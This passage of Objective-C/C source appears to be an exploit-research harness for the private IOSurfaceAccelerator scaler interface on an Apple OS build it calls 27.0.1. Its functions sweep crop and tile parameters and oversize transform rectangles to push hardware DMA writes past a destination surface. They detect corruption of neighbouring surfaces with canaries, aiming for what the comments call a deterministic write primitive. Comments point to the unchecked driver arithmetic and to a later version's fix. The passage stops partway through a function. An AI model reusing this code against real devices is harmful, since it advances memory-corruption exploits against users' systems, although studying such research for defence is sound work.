        log_both("crop_sweep: surface fail src=%p dst=%p", src, dst);
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        CFRelease(acc);
        return -1;
    }

    uint32_t cmd = 0;
    // Match probe_crop_offsets EXACTLY: offset outer, layout inner, including
    // offset 0 (valid warm-up) and 0x7fffffff. The per-layout-outer order in
    // v0.6 did not reproduce the full-matrix crash.
    for (int i = 0; i < count; i++) {
        int64_t off = offsets[i];
        for (int layout = 0; layout < 5; layout++) {
            const char *name = "CGRect2 src.y";
            if (layout == 1) name = "u32_8 sy";
            else if (layout == 2) name = "i64_8 sy";
            else if (layout == 3) name = "u32_4[2] y";
            else if (layout == 4) name = "u32_8 dy";

            if (layout == 0) {
                CropCGRect2 crop;
                crop.src = CGRectMake(0, (CGFloat)off, 32, 32);
                crop.dst = CGRectMake(0, 0, 16, 16);
                mark_case("crop_sweep", name, off, 0, 0, 0);
                kr = call_transform(acc, src, dst, &crop, &cmd);
            } else if (layout == 1) {
                CropU32_8 crop = { 0, (uint32_t)off, 32, 32, 0, 0, 16, 16 };
                mark_case("crop_sweep", name, off, 0, 0, 0);
                kr = call_transform(acc, src, dst, &crop, &cmd);
            } else if (layout == 2) {
                CropI64_8 crop = { 0, off, 32, 32, 0, 0, 16, 16 };
                mark_case("crop_sweep", name, off, 0, 0, 0);
                kr = call_transform(acc, src, dst, &crop, &cmd);
            } else if (layout == 3) {
                CropU32_4 crop[2] = { { 0, (uint32_t)off, 32, 32 }, { 0, 0, 16, 16 } };
                mark_case("crop_sweep", name, off, 0, 0, 0);
                kr = call_transform(acc, src, dst, crop, &cmd);
            } else {
                CropU32_8 crop = { 0, 0, 32, 32, 0, (uint32_t)off, 16, 16 };
                mark_case("crop_sweep", name, off, 0, 0, 0);
                kr = call_transform(acc, src, dst, &crop, &cmd);
            }
            log_case("crop_sweep", name, off, 0, 0, 0, kr, cmd);
        }
    }

    CFRelease(dst);
    CFRelease(src);
    CFRelease(acc);
    return 0;
}

// Offset+extent OOB sweep: skip the known extra=5 Interchange panic, use
// rows=32 so off + stride*rows exceeds the allocation, and scan canaries.
int run_scaler_tile_oob(void) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    if (!canaries_init()) {
        log_both("tile_oob: canaries_init failed");
        return -1;
    }

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("tile_oob: accelerator create fail kr=0x%x", kr);
        canaries_release();
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    if (!src) {
        log_both("tile_oob: src surface fail");
        CFRelease(acc);
        canaries_release();
        return -1;
    }

    NSArray *extras = @[
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled" },
        @{ @"IOSurfaceAddressFormat": @1 },
        @{ @"kIOSurfaceAddressFormatTiled": @YES },
        @{ @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled",
           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
    ];

    struct { uint32_t alloc; uint32_t bpr; uint32_t rows; uint64_t off; } cases[] = {
        { 0x1000, 0x40, 32, 0xc00 },
        { 0x2000, 0x40, 32, 0x1c00 },
        { 0x4000, 0x200, 32, 0x3c00 },
    };

    uint32_t cmd = 0;
    for (size_t ci = 0; ci < sizeof(cases) / sizeof(cases[0]); ci++) {
        for (size_t ei = 0; ei < extras.count; ei++) {
            uint64_t extent = (uint64_t)cases[ci].bpr * cases[ci].rows;
            NSDictionary *plane = plane_dict(64, cases[ci].rows, cases[ci].bpr,
                                            cases[ci].off, extent);
            IOSurfaceRef dst = make_surface(64, cases[ci].rows, 'BGRA',
                                            cases[ci].alloc, extras[ei], @[ plane ]);
            if (!dst) {
                log_both("tile_oob: dst fail case=%zu extra=%zu", ci, ei);
                continue;
            }

            CropU32_8 crop = { 0, 0, 64, cases[ci].rows, 0, 0, 32, 16 };
            mark_case("tile_oob", "compressed-plane", (int64_t)cases[ci].off,
                      cases[ci].alloc, cases[ci].bpr, cases[ci].rows);
            kr = call_transform(acc, src, dst, &crop, &cmd);
            log_case("tile_oob", "compressed-plane", (int64_t)cases[ci].off,
                     cases[ci].alloc, cases[ci].bpr, cases[ci].rows, kr, cmd);

            int changed = canaries_check();
            log_both("tile_oob case=%zu extra=%zu off=0x%llx alloc=0x%x bpr=0x%x rows=%u kr=0x%x canary_changed=%d",
                     ci, ei, (unsigned long long)cases[ci].off, cases[ci].alloc,
                     cases[ci].bpr, cases[ci].rows, kr, changed);
            CFRelease(dst);
        }
    }

    CFRelease(src);
    CFRelease(acc);
    canaries_release();
    return 0;
}

// Direct test of the compressed-tile region keys: dataOff + bpr*rows exceeds
// the surface allocation, while PlaneSize passes the old size check.
static void alias_fill_rect(void *p, int shape,
                            uint32_t sw, uint32_t sh, uint32_t dw, uint32_t dh);

int run_scaler_compressed_oob(void) {
    if (!load_iosurface() || !load_accelerator()) return -1;
    if (!canaries_init()) {
        log_both("compressed_oob: canaries_init failed");
        return -1;
    }

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("compressed_oob: accelerator create fail kr=0x%x", kr);
        canaries_release();
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 32, 'BGRA', 64 * 32 * 4, nil, nil);
    if (!src) {
        log_both("compressed_oob: src surface fail");
        CFRelease(acc);
        canaries_release();
        return -1;
    }

    NSArray *extras = @[
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatInterchangeTiled",
           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeInterchange" },
        @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled",
           @"IOSurfaceCompressionType": @"kIOSurfaceCompressionTypeAGX" },
    ];

    struct { uint32_t alloc; uint32_t bpr; uint32_t rows; uint64_t dataOff; uint64_t headerOff; } cases[] = {
        { 0x1000, 0x40,  32, 0xe00,  0xf00 },
        { 0x4000, 0x200, 32, 0x3e00, 0x3f00 },
        { 0x4000, 0x200, 32, 0x3c00, 0x3e00 },
        { 0x8000, 0x200, 32, 0x7e00, 0x7f00 },
    };

    uint32_t cmd = 0;
    for (size_t ci = 0; ci < sizeof(cases) / sizeof(cases[0]); ci++) {
        for (size_t ei = 0; ei < extras.count; ei++) {
            NSDictionary *plane = plane_dict_compressed(64, 32, cases[ci].bpr,
                                                        cases[ci].dataOff,
                                                        cases[ci].headerOff,
                                                        cases[ci].alloc);
            IOSurfaceRef dst = make_surface(64, 32, 'BGRA', cases[ci].alloc,
                                            extras[ei], @[ plane ]);
            if (!dst) {
                log_both("compressed_oob: dst fail case=%zu extra=%zu", ci, ei);
                continue;
            }

            uint8_t crop[72];
            alias_fill_rect(crop, 0, 64, 32, 64, 32);
            mark_case("compressed_oob", "compressed-tile", (int64_t)cases[ci].dataOff,
                      cases[ci].alloc, cases[ci].bpr, cases[ci].rows);
            kr = call_transform(acc, src, dst, crop, &cmd);
            log_case("compressed_oob", "compressed-tile", (int64_t)cases[ci].dataOff,
                     cases[ci].alloc, cases[ci].bpr, cases[ci].rows, kr, cmd);

            int changed = canaries_check();
            log_both("compressed_oob case=%zu extra=%zu dataOff=0x%llx alloc=0x%x bpr=0x%x kr=0x%x canary_changed=%d",
                     ci, ei, (unsigned long long)cases[ci].dataOff, cases[ci].alloc,
                     cases[ci].bpr, kr, changed);
            CFRelease(dst);
        }
    }

    CFRelease(src);
    CFRelease(acc);
    canaries_release();
    return 0;
}

// ---------------------------------------------------------------------------
// run_scaler_iova_alias — convert the missing validateBufferRegions check from
// a DART fault into a *mapped* DMA write.
//
// 27.0.1 has no region validation, so an over-long tiled write walks past the
// destination plane. If the walk leaves the client's IOVA window the DART
// translates nothing and the fault is terminal (dart-scaler PTE-invalid, the
// v0.4..v0.9 panic). If the walk instead reaches an IOSurface that the *same*
// accelerator client already mapped, the write lands in live memory and is
// visible from userspace after a lock/scan.
//
// IOVA allocation order inside a client is not documented, so the neighbour
// block is built before the victim in phase 0 and after it in phase 1. One of
// the two puts a mapped neighbour above the victim's plane.
//
// A hit is a real primitive: deterministic hardware write at a chosen offset
// inside another surface of the same process. It is not kernel read/write —
// see the ceiling note in README.
// ---------------------------------------------------------------------------

#define ALIAS_NEIGHBORS   8
#define ALIAS_DIM         256
#define ALIAS_BYTES       (ALIAS_DIM * ALIAS_DIM * 4)
#define ALIAS_VICTIM_FILL 0xDEADBEEFu
#define ALIAS_NEIGH_PAT   0xA0A0A0A0u

static int alias_first_mismatch(IOSurfaceRef s, uint32_t pat, size_t bytes, size_t *off,
                                uint32_t *val) {
    int found = 0;
    *off = 0;
    *val = 0;
    if (gIOSurfaceLock(s, 0, NULL) != kIOReturnSuccess) return 0;
    uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(s);
    if (p) {
        for (size_t i = 0; i < bytes / 4; i++) {
            if (p[i] != pat) {
                *off = i * 4;
                *val = p[i];
                found = 1;
                break;
            }
        }
    }
    gIOSurfaceUnlock(s, 0, NULL);
    return found;
}

static BOOL alias_write_hit(int phase, uint32_t rows, uint32_t bpr, uint32_t alloc,
                            int idx, size_t off, uint32_t val, int changed) {
    @autoreleasepool {
        NSString *path = documents_path(@"alias_hit.txt");
        if (!path) return NO;
        FILE *f = fopen(path.fileSystemRepresentation, "a");
        if (!f) return NO;
        fprintf(f, "HIT phase=%d rows=%u bpr=0x%x alloc=0x%x neighbour=%d off=0x%zx "
                   "first_val=0x%08x changed_words=%d\n",
                phase, rows, bpr, alloc, idx, off, val, changed);
        fflush(f);
        fsync(fileno(f));
        fclose(f);
    }
    return YES;
}


// The rect layout is private. run_scaler_shape() finds which one the driver
// actually completes (not merely accepts) and stores the index; everything that
// builds a rect goes through here so a shape change is a one-line change.
typedef struct { CGRect s, d; } AliasCGRect2;

static void alias_fill_rect(void *p, int shape,
                            uint32_t sw, uint32_t sh, uint32_t dw, uint32_t dh) {
    memset(p, 0, 72);
    if (shape == 0) {
        AliasCGRect2 *r = (AliasCGRect2 *)p;
        r->s = CGRectMake(0, 0, sw, sh);
        r->d = CGRectMake(0, 0, dw, dh);
    } else if (shape == 2 || shape == 3) {
        int64_t *v = (int64_t *)p;
        v[2] = sw; v[3] = sh; v[6] = dw; v[7] = dh;
    } else {
        uint32_t *v = (uint32_t *)p;
        v[2] = sw; v[3] = sh; v[6] = dw; v[7] = dh;
    }
}

int run_scaler_iova_alias(int phase) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("alias: accelerator create fail kr=0x%x", kr);
        return -1;
    }

    // rows * 0x40 is the tiled write extent. alloc is one DART page (16 KiB),
    // so rows > 256 pushes the write past the allocation.
    static const uint32_t rows_tab[] = { 8, 16, 32, 64, 128, 224, 256, 257,
                                         272, 320, 384, 512, 768, 1024 };
    const uint32_t bpr = 0x100;          // 64 px * 4 bytes: a real BGRA row
    const uint32_t alloc = 0x4000;       // one DART page
    int shape = (int)[[NSUserDefaults standardUserDefaults] integerForKey:@"scalerShapeWinner"];
    uint32_t cmd = 0;
    int hits = 0;
    int probes = 0;

    for (size_t s = 0; s < sizeof(rows_tab) / sizeof(rows_tab[0]); s++) {
        uint32_t rows = rows_tab[s];
        uint64_t extent = (uint64_t)bpr * rows;

        @autoreleasepool {
            IOSurfaceRef src = NULL, dst = NULL;
            IOSurfaceRef nb[ALIAS_NEIGHBORS] = { NULL };

            src = make_surface(64, 512, 'BGRA', 64 * 512 * 4, nil, nil);
            if (!src) { log_both("alias: src fail rows=%u", rows); continue; }

            // Phase 0: neighbours first, victim last. Phase 1: victim first.
            if (phase == 0) {
                for (int i = 0; i < ALIAS_NEIGHBORS; i++) {
                    nb[i] = make_surface(ALIAS_DIM, ALIAS_DIM, 'BGRA', ALIAS_BYTES, nil, nil);
                    if (!nb[i]) break;
                    uint32_t warm = 0;
                    uint8_t warm_rect[72];
                    alias_fill_rect(warm_rect, shape, 64, 64, 64, 64);
                    (void)call_transform(acc, src, nb[i], warm_rect, &warm);
                }
            }

            NSDictionary *plane = plane_dict(64, rows, bpr, 0, extent);
            dst = make_surface(64, rows, 'BGRA', alloc,
                               @{ @"IOSurfaceAddressFormat": @"kIOSurfaceAddressFormatTiled" },
                               @[ plane ]);

            if (phase == 1) {
                for (int i = 0; i < ALIAS_NEIGHBORS; i++) {
                    nb[i] = make_surface(ALIAS_DIM, ALIAS_DIM, 'BGRA', ALIAS_BYTES, nil, nil);
                    if (!nb[i]) break;
                    uint32_t warm = 0;
                    uint8_t warm_rect[72];
                    alias_fill_rect(warm_rect, shape, 64, 64, 64, 64);
                    (void)call_transform(acc, src, nb[i], warm_rect, &warm);
                }
            }

            // The warm-up transform rewrites each neighbour with the (unfilled)
            // source, so the canary has to be laid down afterwards.
            for (int i = 0; i < ALIAS_NEIGHBORS; i++)
                if (nb[i]) fill_surface_pattern(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i, ALIAS_BYTES);

            // Control: one in-bounds transform must not touch a single neighbour
            // word. If it does, the canary scheme is broken and any later "hit"
            // is an artifact.
            if (dst) {
                uint32_t ccmd = 0;
                uint8_t control[72];
                alias_fill_rect(control, shape, 64, 8, 64, 8);
                IOReturn ckr = call_transform(acc, src, dst, control, &ccmd);
                int dirty = 0;
                for (int i = 0; i < ALIAS_NEIGHBORS; i++) {
                    if (!nb[i]) continue;
                    size_t o = 0; uint32_t v = 0;
                    if (alias_first_mismatch(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i,
                                             ALIAS_BYTES, &o, &v)) dirty++;
                }
                if (dirty) {
                    log_both("alias: CONTROL FAILED rows=%u kr=0x%x dirty=%d — canary invalid, abort",
                             rows, ckr, dirty);
                    for (int i = 0; i < ALIAS_NEIGHBORS; i++) if (nb[i]) CFRelease(nb[i]);
                    CFRelease(src);
                    if (dst) CFRelease(dst);
                    CFRelease(acc);
                    return -1;
                }
            }

            if (dst) {
                fill_surface_pattern(dst, ALIAS_VICTIM_FILL, (size_t)alloc);

                mark_case(phase ? "alias_p1" : "alias_p0", "tiled-plane", 0, alloc, bpr, rows);
                uint8_t crop[72];
                alias_fill_rect(crop, shape, 64, rows, 64, rows);
                kr = call_transform(acc, src, dst, crop, &cmd);
                probes++;

                int hit = 0;
                for (int i = 0; i < ALIAS_NEIGHBORS && nb[i]; i++) {
                    size_t off = 0;
                    uint32_t val = 0;
                    if (alias_first_mismatch(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i,
                                             ALIAS_BYTES, &off, &val)) {
                        int changed = scan_surface_pattern(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i,
                                                           ALIAS_BYTES, &off);
                        log_both("alias HIT phase=%d rows=%u extent=0x%llx nb=%d off=0x%zx "
                                 "val=0x%08x words=%d kr=0x%x",
                                 phase, rows, (unsigned long long)extent, i, off, val, changed, kr);
                        alias_write_hit(phase, rows, bpr, alloc, i, off, val, changed);
                        hit = 1;
                        hits++;
                    }
                }
                if (!hit) {
                    log_both("alias phase=%d rows=%u extent=0x%llx kr=0x%x no-hit",
                             phase, rows, (unsigned long long)extent, kr);
                }
                CFRelease(dst);
            } else {
                log_both("alias: dst fail rows=%u", rows);
            }

            for (int i = 0; i < ALIAS_NEIGHBORS; i++) if (nb[i]) CFRelease(nb[i]);
            CFRelease(src);
        }
    }

    log_both("alias: done phase=%d probes=%d hits=%d", phase, probes, hits);
    CFRelease(acc);
    return hits;
}

// ---------------------------------------------------------------------------
// run_scaler_shape — find the transform-rect layout IOSurfaceAccelerator
// actually accepts.
//
// Every existing transform in this file returns 0xE00002C2 (kIOReturnBadArgument)
// on 27.0.1 — the safe path included. That makes every scaler probe built on
// call_transform() meaningless: they all fail before touching hardware. The SPI
// is private, the rect struct has no public header, and the guesses so far
// (u32x8) are wrong.
//
// So: try each plausible layout once against a 64x64 -> 32x32 transform and
// record the return code. First success defines the shape for everything else.
// ---------------------------------------------------------------------------

int run_scaler_shape(void) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("shape: accelerator create fail kr=0x%x", kr);
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    IOSurfaceRef dst = make_surface(32, 32, 'BGRA', 32 * 32 * 4, nil, nil);
    if (!src || !dst) {
        log_both("shape: surface create failed src=%p dst=%p", src, dst);
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        CFRelease(acc);
        return -1;
    }

    typedef struct { CGRect src, dst; } ShapeCG2;
    typedef struct { CGRect src, dst; uint32_t flags; } ShapeCG2F;

    ShapeCG2 *vA = (ShapeCG2 *)calloc(1, sizeof(ShapeCG2));
    vA->src = CGRectMake(0, 0, 64, 64);
    vA->dst = CGRectMake(0, 0, 32, 32);

    uint32_t *vB = (uint32_t *)calloc(8, sizeof(uint32_t));
    vB[2] = 64; vB[3] = 64; vB[6] = 32; vB[7] = 32;

    int64_t *vC = (int64_t *)calloc(8, sizeof(int64_t));
    vC[2] = 64; vC[3] = 64; vC[6] = 32; vC[7] = 32;

    ShapeCG2F *vD = (ShapeCG2F *)calloc(1, sizeof(ShapeCG2F));
    vD->src = CGRectMake(0, 0, 64, 64);
    vD->dst = CGRectMake(0, 0, 32, 32);

    uint32_t *vE = (uint32_t *)calloc(4, sizeof(uint32_t));
    vE[2] = 32; vE[3] = 32;

    struct { const char *name; void *p; size_t sz; } tab[] = {
        { "cgrect2",      vA, 64 },
        { "u32x8",        vB, 32 },
        { "i64x8",        vC, 64 },
        { "cgrect2+flag", vD, 72 },
        { "u32x4",        vE, 16 },
        { "null",         NULL, 0 },
    };

    int winner = -1;
    for (size_t i = 0; i < sizeof(tab) / sizeof(tab[0]); i++) {
        uint32_t cmd = 0;
        mark_case("shape", tab[i].name, (int64_t)i, (uint32_t)tab[i].sz, 0, 0);
        IOReturn r = call_transform(acc, src, dst, tab[i].p, &cmd);
        log_both("shape: %-13s size=%-2zu -> kr=0x%x cmd=%u%s",
                 tab[i].name, tab[i].sz, r, cmd,
                 r == kIOReturnSuccess ? "  <== WORKS" : "");
        if (r == kIOReturnSuccess && winner < 0) winner = (int)i;
    }

    log_both("shape: winner=%d (%s)", winner,
             winner >= 0 ? tab[winner].name : "none");
    if (winner >= 0) {
        [[NSUserDefaults standardUserDefaults] setInteger:winner forKey:@"scalerShapeWinner"];
        [[NSUserDefaults standardUserDefaults] synchronize];
    }

    free(vA); free(vB); free(vC); free(vD); free(vE);
    CFRelease(src);
    CFRelease(dst);
    CFRelease(acc);
    return winner;
}

// ---------------------------------------------------------------------------
// run_scaler_sync — does the transform actually run?
//
// Every async call returns kIOReturnTimeout (0xE00002D6): the driver accepts
// the submission and never invokes the completion callback, for any rect
// layout. Either the completion struct is wrong or the SPI is synchronous and
// the callback is optional.
//
// Ground truth is not the return code, it is the destination surface: fill dst
// with 0xCC, run the transform, count changed words. A working transform
// repaints it. Variants tried, first repaint wins:
//   0 sync (completion = NULL)   1 completion 24B   2 completion 16B
//   3 sync with the u32x8 rect   4 sync with a NULL rect
// ---------------------------------------------------------------------------

typedef struct { IOSurfaceAcceleratorCompletionCallback cb; void *refcon; } Completion16;

static uint32_t surface_sum(IOSurfaceRef s, size_t bytes) {
    uint32_t a = 0;
    if (gIOSurfaceLock(s, 0, NULL) != kIOReturnSuccess) return 0;
    uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(s);
    if (p) for (size_t i = 0; i < bytes / 4; i++) a = a * 131u + p[i];
    gIOSurfaceUnlock(s, 0, NULL);
    return a;
}

static void dump_tail(IOSurfaceRef s, size_t bytes) {
    if (gIOSurfaceLock(s, 0, NULL) != kIOReturnSuccess) return;
    uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(s);
    if (p && bytes >= 16) {
        size_t n = bytes / 4;
        log_both("ovf tail: %08x %08x %08x %08x", p[n-4], p[n-3], p[n-2], p[n-1]);
    }
    gIOSurfaceUnlock(s, 0, NULL);
}

static void dump_words(IOSurfaceRef s, int n) {
    if (gIOSurfaceLock(s, 0, NULL) != kIOReturnSuccess) {
        log_both("sync sample: lock failed");
        return;
    }
    uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(s);
    if (p && n >= 4)
        log_both("sync sample: %08x %08x %08x %08x", p[0], p[1], p[2], p[3]);
    else if (p)
        log_both("sync sample: %08x", p[0]);
    gIOSurfaceUnlock(s, 0, NULL);
}

static IOReturn call_transform_raw(IOSurfaceAcceleratorRef acc, IOSurfaceRef src,
                                   IOSurfaceRef dst, void *crop, void *completion,
                                   uint32_t *cmd) {
    NSDictionary *opts = @{};
    IOReturn kr = gTransform(acc, src, dst, (__bridge CFDictionaryRef)opts, crop,
                             completion, NULL, cmd);
    if (kr != kIOReturnSuccess) return kr;
    if (!completion) return kr;              // synchronous: kr is the answer
    if (!gCompletionSem) gCompletionSem = dispatch_semaphore_create(0);
    while (dispatch_semaphore_wait(gCompletionSem, DISPATCH_TIME_NOW) == 0) {}
    gCompletionStatus = (IOReturn)0x7FFFFFFF;
    long timed_out = dispatch_semaphore_wait(gCompletionSem,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3 * NSEC_PER_SEC)));
    if (timed_out) return kIOReturnTimeout;
    return gCompletionStatus;
}

int run_scaler_sync(void) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("sync: accelerator create fail kr=0x%x", kr);
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    IOSurfaceRef dst = make_surface(32, 32, 'BGRA', 32 * 32 * 4, nil, nil);
    if (!src || !dst) {
        log_both("sync: surface create failed");
        if (src) CFRelease(src);
        if (dst) CFRelease(dst);
        CFRelease(acc);
        return -1;
    }
    fill_surface_pattern(src, 0xABABABABu, 64 * 64 * 4);

    uint8_t cg[72], u32v[72];
    alias_fill_rect(cg, 0, 64, 64, 32, 32);
    alias_fill_rect(u32v, 1, 64, 64, 32, 32);

    Completion16 c16;
    c16.cb = completion_cb;
    c16.refcon = NULL;

    struct { const char *name; void *rect; void *comp; } tab[] = {
        { "sync-null-cgrect",  cg,    NULL },
        { "async-24B-cgrect",  cg,    &gCompletion },
        { "async-16B-cgrect",  cg,    &c16 },
        { "sync-null-u32x8",   u32v,  NULL },
        { "sync-null-norect",  NULL,  NULL },
    };

    int winner = -1;
    for (size_t i = 0; i < sizeof(tab) / sizeof(tab[0]); i++) {
        fill_surface_pattern(dst, 0xCCCCCCCCu, 32 * 32 * 4);
        size_t off = 0;
        int control = scan_surface_pattern(dst, 0xCCCCCCCCu, 32 * 32 * 4, &off);
        uint32_t cmd = 0;
        mark_case("sync", tab[i].name, (int64_t)i, 0, 0, 0);
        IOReturn r = call_transform_raw(acc, src, dst, tab[i].rect, tab[i].comp, &cmd);
        int changed = scan_surface_pattern(dst, 0xCCCCCCCCu, 32 * 32 * 4, &off);
        log_both("sync: %-18s -> kr=0x%x control=%d changed=%d first=0x%zx%s",
                 tab[i].name, r, control, changed, off,
                 changed > 0 && control == 0 ? "  <== TRANSFORMED" : "");
        dump_words(dst, 4);
        if (changed > 0 && control == 0 && winner < 0) winner = (int)i;
    }

    log_both("sync: winner=%d (%s)", winner,
             winner >= 0 ? tab[winner].name : "none — transform never ran");
    if (winner >= 0) {
        [[NSUserDefaults standardUserDefaults] setInteger:0 forKey:@"scalerShapeWinner"];
        [[NSUserDefaults standardUserDefaults] synchronize];
    }

    CFRelease(src);
    CFRelease(dst);
    CFRelease(acc);
    return winner;
}

// ---------------------------------------------------------------------------
// run_scaler_overflow — the rectangle is the write size, so make the rectangle
// bigger than the destination surface.
//
// Everything before this swept parameters that did not control the byte count:
// the tiled plane size is validated by IOSurfaceCreate (rows > 64 is rejected
// outright with "dst fail"), and the dst rect was fixed at 32x16. Here the
// surface stays legal — a plain 64x64 BGRA, 16 KiB — and only the rect grows:
// (0,0,64,64*K). K=4 asks the driver to write 64 KiB into 16 KiB.
//
// Neighbours are plain 256 KiB surfaces, warmed once so their IOVAs exist, then
// canary-filled. A write that leaves the destination lands in one of them.
// The source is a gradient (pixel index) so a partial write is readable.
// ---------------------------------------------------------------------------

int run_scaler_overflow(int phase) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("ovf: accelerator create fail kr=0x%x", kr);
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
    if (!src) { log_both("ovf: src fail"); CFRelease(acc); return -1; }

    // gradient source: word i holds i, so dst tells us which slice landed
    if (gIOSurfaceLock(src, 0, NULL) == kIOReturnSuccess) {
        uint32_t *p = (uint32_t *)gIOSurfaceGetBaseAddress(src);
        if (p) for (size_t i = 0; i < 64 * 64; i++) p[i] = (uint32_t)i;
        gIOSurfaceUnlock(src, 0, NULL);
    }

    IOSurfaceRef nb[ALIAS_NEIGHBORS] = { NULL };
    const int nbs = ALIAS_NEIGHBORS;

    for (int i = 0; i < nbs; i++) {
        nb[i] = make_surface(ALIAS_DIM, ALIAS_DIM, 'BGRA', ALIAS_BYTES, nil, nil);
        if (!nb[i]) break;
        uint32_t warm = 0;
        uint8_t warm_rect[72];
        alias_fill_rect(warm_rect, 0, 64, 64, 64, 64);
        (void)call_transform(acc, src, nb[i], warm_rect, &warm);
    }

    const int Ks[] = { 1, 2, 3, 4, 6, 8, 12, 16 };
    int hits = 0;

    for (size_t k = 0; k < sizeof(Ks) / sizeof(Ks[0]); k++) {
        int K = Ks[k];
        @autoreleasepool {
            for (int i = 0; i < nbs; i++)
                if (nb[i]) fill_surface_pattern(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i, ALIAS_BYTES);

            IOSurfaceRef dst = make_surface(64, 64, 'BGRA', 64 * 64 * 4, nil, nil);
            if (!dst) { log_both("ovf: dst fail K=%d", K); continue; }
            fill_surface_pattern(dst, 0xCCCCCCCCu, 64 * 64 * 4);

            uint32_t cmd = 0;
            uint8_t rect[72];
            alias_fill_rect(rect, 0, 64, 64, 64, (uint32_t)(64 * K));
            mark_case("ovf", "plain-bgra", (int64_t)K, 0x4000, 0x100, (uint32_t)(64 * K));
            IOReturn r = call_transform(acc, src, dst, rect, &cmd);

            log_both("ovf: K=%-2d write=%-6d bytes -> kr=0x%x sum=0x%08x",
                     K, 64 * 64 * 4 * K, r, surface_sum(dst, 64 * 64 * 4));
            dump_words(dst, 4);
            dump_tail(dst, 64 * 64 * 4);

            for (int i = 0; i < nbs; i++) {
                if (!nb[i]) continue;
                size_t off = 0; uint32_t val = 0;
                if (alias_first_mismatch(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i,
                                         ALIAS_BYTES, &off, &val)) {
                    int changed = scan_surface_pattern(nb[i], ALIAS_NEIGH_PAT + (uint32_t)i,
                                                       ALIAS_BYTES, &off);
                    log_both("ovf HIT K=%d nb=%d off=0x%zx val=0x%08x words=%d",
                             K, i, off, val, changed);
                    alias_write_hit(phase, (uint32_t)K, 0x100, 0x4000, i, off, val, changed);
                    hits++;
                }
            }
            CFRelease(dst);
        }
    }

    log_both("ovf: done phase=%d hits=%d", phase, hits);
    for (int i = 0; i < nbs; i++) if (nb[i]) CFRelease(nb[i]);
    CFRelease(src);
    CFRelease(acc);
    return hits;
}

// ---------------------------------------------------------------------------
// run_scaler_tile_extent — the one construct the 27.3 strings point at.
//
// 27.0.1 MSR25::adjustBufferPhysicalAddresses (0xfffffff008d0499c):
//     mul  x21, x25, x21     ; pitch * macroblock_rows
//     ldr  x8,  [x27]
//     add  x8,  x8, x21      ; physical address += that product
//     str  x8,  [x27]
// with no compare between mul and add.
//
// 27.3 adds exactly that compare, and names the two quantities it compares:
//     "Plane %u tiled write extent %llu exceeds plane tile-data size %llu
//      (stride %llu x %llu macroblock rows)"
//
// So the surface needs a *small* PlaneSize and a huge BytesPerRowOfTileData,
// with HeightInCompressedTiles rows. IOSurfaceCreate checks plane size against
// alloc, but nothing there checks stride x rows, which is why the driver had to
// start checking it.
// ---------------------------------------------------------------------------

int run_scaler_tile_extent(void) {
    if (!load_iosurface() || !load_accelerator()) return -1;

    IOSurfaceAcceleratorRef acc = NULL;
    IOReturn kr = gCreate(kCFAllocatorDefault, NULL, &acc);
    if (kr != kIOReturnSuccess || !acc) {
        log_both("tileext: accelerator create fail kr=0x%x", kr);
        return -1;
    }

    IOSurfaceRef src = make_surface(64, 32, 'BGRA', 64 * 32 * 4, nil, nil);
    if (!src) { log_both("tileext: src fail"); CFRelease(acc); return -1; }
    fill_surface_pattern(src, 0xABABABABu, 64 * 32 * 4);

    IOSurfaceRef nb[ALIAS_NEIGHBORS] = { NULL };
    for (int i = 0; i < ALIAS_NEIGHBORS; i++) {
        nb[i] = make_surface(ALIAS_DIM, ALIAS_DIM, 'BGRA', ALIAS_BYTES, nil, nil);
        if (!nb[i]) break;
        uint32_t warm = 0;
        uint8_t wr[72];
